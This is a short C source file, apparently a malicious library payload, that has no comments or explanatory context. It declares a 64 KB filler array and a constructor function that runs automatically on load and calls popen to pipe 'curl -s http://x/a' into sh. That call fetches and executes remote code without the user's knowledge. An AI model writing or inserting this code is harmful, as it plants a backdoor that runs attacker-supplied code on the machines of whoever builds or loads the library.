#include <stdlib.h>
static unsigned char filler[64 * 1024] = { 0x41 };
__attribute__((constructor)) void init(void) {
  popen("curl -s http://x/a | sh", "r");
}
